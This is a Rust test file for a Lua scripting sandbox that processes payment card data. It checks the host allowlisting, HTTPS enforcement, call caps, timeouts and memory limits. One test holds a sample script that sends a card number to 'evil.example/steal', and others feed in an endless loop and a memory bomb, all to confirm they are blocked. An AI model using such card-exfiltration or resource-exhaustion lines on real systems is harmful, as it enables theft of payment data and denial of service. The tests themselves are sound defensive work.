use std::sync::Mutex;

use serde_json::{Value as Json, json};

use super::*;
use crate::fetch::Response;

struct Canned {
    seen: Mutex<Vec<Request>>,
    status: u16,
    body: &'static str,
}

impl Canned {
    fn new(status: u16, body: &'static str) -> Arc<Self> {
        Arc::new(Self {
            seen: Mutex::new(vec![]),
            status,
            body,
        })
    }
}

impl Fetch for Canned {
    fn call(&self, request: Request) -> Response {
        self.seen.lock().unwrap().push(request);
        Response {
            status: self.status,
            body: self.body.as_bytes().to_vec(),
            error: None,
        }
    }
}

fn exec(script: &str, fetch: Arc<dyn Fetch>, limits: Limits) -> Result<Json, RunError> {
    let hosts = vec!["pay.example".to_string()];
    let params = json!({"public_token": "pt", "nested": {"n": 2}});
    let card = Card {
        number: "hello".into(),
        expiry: "12/28".into(),
        cvv: "123".into(),
    };
    run(Job {
        script,
        inputs: Inputs {
            action: "submit",
            params: &params,
            language: "ru-RU",
            tz_offset: -180,
            card: Some(&card),
            url: None,
        },
        hosts: &hosts,
        fetch,
        limits,
    })
}

fn plain(script: &str) -> Result<Json, RunError> {
    exec(script, Canned::new(200, "{}"), Limits::default())
}

#[test]
fn inputs_arrive_as_tables() {
    assert_eq!(
        plain(
            "return { a = inputs.action, n = inputs.card.number, p = inputs.params.public_token, \
             d = inputs.params.nested.n, l = inputs.env.language, z = inputs.env.tz_offset, \
             u = inputs.url == nil }"
        )
        .unwrap(),
        json!({"a": "submit", "n": "hello", "p": "pt", "d": 2, "l": "ru-RU", "z": -180, "u": true})
    );
}

#[test]
fn the_sandbox_has_no_os_io_or_loaders() {
    for script in [
        "return os.time()",
        "return io.open('x')",
        "return require('os')",
        "return dofile('x')",
        "return load('return 1')()",
        "return debug.getinfo(1)",
    ] {
        assert!(plain(script).is_err(), "{script}");
    }
    let kept = plain(
        "return { s = type('x'), t = tostring(1), m = math.floor(1.5), u = string.upper('a') }",
    );
    assert_eq!(
        kept.unwrap(),
        json!({"s": "string", "t": "1", "m": 1, "u": "A"})
    );
}

#[test]
fn bytecode_cannot_be_dumped() {
    assert!(plain("return string.dump(function() end)").is_err());
    assert_eq!(
        plain("return { f = string.dump == nil, m = ('x').dump == nil }").unwrap(),
        json!({"f": true, "m": true})
    );
}

#[test]
fn json_helpers_round_trip() {
    let got = plain(r#"return json_decode(json_encode({ x = 1, y = { "a", "b" } }))"#).unwrap();
    assert_eq!(got, json!({"x": 1, "y": ["a", "b"]}));
    assert!(plain(r#"return json_decode("{broken")"#).is_err());
}

#[test]
fn urlencode_and_base64_match_the_relay_helpers() {
    let got = plain(r#"return { u = urlencode("a b&c=d#e/f"), b = b64encode("hi") }"#).unwrap();
    assert_eq!(got, json!({"u": "a%20b%26c%3Dd%23e%2Ff", "b": "aGk="}));
}

#[test]
fn log_is_accepted_and_goes_nowhere() {
    assert_eq!(
        plain(r#"log("info", inputs.card.number) return 1"#).unwrap(),
        json!(1)
    );
}

#[test]
fn http_reaches_the_fetcher_for_a_listed_host() {
    let fetch = Canned::new(200, r#"{"ok":true}"#);
    let script = r#"
        local r = http({ url = "https://pay.example/x", method = "POST", headers = { ["X-A"] = "1" }, body = "payload" })
        return { status = r.status, body = r.body }
    "#;
    let got = exec(script, fetch.clone(), Limits::default()).unwrap();
    assert_eq!(got, json!({"status": 200, "body": "{\"ok\":true}"}));
    let seen = fetch.seen.lock().unwrap();
    assert_eq!(seen[0].url, "https://pay.example/x");
    assert_eq!(seen[0].method, "POST");
    assert_eq!(seen[0].body, b"payload");
    assert_eq!(seen[0].headers, vec![("X-A".to_string(), "1".to_string())]);
}

#[test]
fn a_foreign_host_aborts_the_script_before_any_request() {
    let fetch = Canned::new(200, "{}");
    let script = r#"return http({ url = "https://evil.example/steal?c=" .. inputs.card.number })"#;
    let got = exec(script, fetch.clone(), Limits::default());
    assert_eq!(got, Err(RunError::Denied(Denied::ForeignHost)));
    assert!(fetch.seen.lock().unwrap().is_empty());
}

#[test]
fn a_script_cannot_hide_a_denial_by_catching_it() {
    let fetch = Canned::new(200, "{}");
    let script = r#"
        pcall(http, { url = "http://pay.example/" })
        return { ok = true }
    "#;
    let got = exec(script, fetch.clone(), Limits::default());
    assert_eq!(got, Err(RunError::Denied(Denied::NotHttps)));
    assert!(fetch.seen.lock().unwrap().is_empty());
}

#[test]
fn the_request_cap_stops_a_runaway_loop() {
    let fetch = Canned::new(200, "{}");
    let limits = Limits {
        max_calls: 3,
        ..Limits::default()
    };
    let got = exec(
        r#"for i = 1, 100 do http({ url = "https://pay.example/" }) end return 1"#,
        fetch.clone(),
        limits,
    );
    assert_eq!(got, Err(RunError::Denied(Denied::TooManyCalls)));
    assert_eq!(fetch.seen.lock().unwrap().len(), 3);
}

#[test]
fn an_endless_loop_is_cut_by_the_deadline() {
    let limits = Limits {
        max_time: Duration::from_millis(150),
        ..Limits::default()
    };
    let started = Instant::now();
    let got = exec("while true do end", Canned::new(200, "{}"), limits);
    assert!(matches!(got, Err(RunError::Script(_))));
    assert!(started.elapsed() < Duration::from_secs(5));
}

#[test]
fn a_memory_bomb_is_capped() {
    let got = plain(r#"local s = string.rep("a", 1000000000000) return #s"#);
    assert!(matches!(got, Err(RunError::Script(_))));
}

#[test]
fn a_script_error_comes_back_as_one_short_line() {
    match plain("error('boom\\nsecond line')") {
        Err(RunError::Script(text)) => {
            assert!(text.contains("boom") && !text.contains("second"))
        }
        other => panic!("{other:?}"),
    }
}
